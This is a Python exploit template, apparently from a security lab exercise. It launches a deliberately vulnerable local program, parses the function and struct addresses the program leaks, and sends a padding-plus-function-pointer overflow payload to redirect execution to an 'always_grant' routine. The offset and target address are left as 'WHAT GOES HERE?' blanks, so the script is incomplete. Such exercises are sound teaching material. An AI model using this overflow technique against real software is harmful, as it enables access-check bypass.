import subprocess
import struct
import re

# Start the vulnerable program
proc = subprocess.Popen(
    ["./cfb.exe"],
    stdin=subprocess.PIPE,
    stdout=subprocess.PIPE,
    stderr=subprocess.PIPE
)

# Variables to store addresses
always_grant_addr = None
check_user_addr = None
user_addr = None
action_addr = None

# Read stdout until we reach the input prompt
while True:
    line = proc.stdout.readline()
    if not line:
        break
    decoded = line.decode(errors='ignore')  # ignore non-UTF-8 bytes
    print(decoded, end="")  # Optional: show debug output

    # Parse addresses
    m = re.search(r'address of always_grant\(\) = (0x[0-9a-fA-F]+)', decoded)
    if m:
        always_grant_addr = int(m.group(1), 16)

    m = re.search(r'address of check_user\(\)\s+= (0x[0-9a-fA-F]+)', decoded)
    if m:
        check_user_addr = int(m.group(1), 16)

    m = re.search(r'&e\.user\s+=\s+(0x[0-9a-fA-F]+)', decoded)
    if m:
        user_addr = int(m.group(1), 16)

    m = re.search(r'&e\.action\s+=\s+(0x[0-9a-fA-F]+)', decoded)
    if m:
        action_addr = int(m.group(1), 16)

    if "enter your data" in decoded:
        break

# Validate we have all addresses
if None in (always_grant_addr, check_user_addr, user_addr, action_addr):
    print("[-] Could not parse all required addresses")
    proc.terminate()
    exit(1)

OFFSET = 16 #WHAT GOES HERE?
FUNCTION_LOCATION = None #WHAT GOES HERE?
print(f"[+] Calculated OFFSET = {OFFSET} bytes")
print(f"[+] Using address = {hex(FUNCTION_LOCATION)}")

# Build the payload: 'A'*OFFSET + little-endian 8-byte function pointer
payload = b"A" * OFFSET + struct.pack("<Q", FUNCTION_LOCATION)

proc.stdin.write(payload)
proc.stdin.flush()
proc.stdin.close()

out = proc.stdout.read()
err = proc.stderr.read()
print(out.decode(errors='ignore'))
print(err.decode(errors='ignore'))
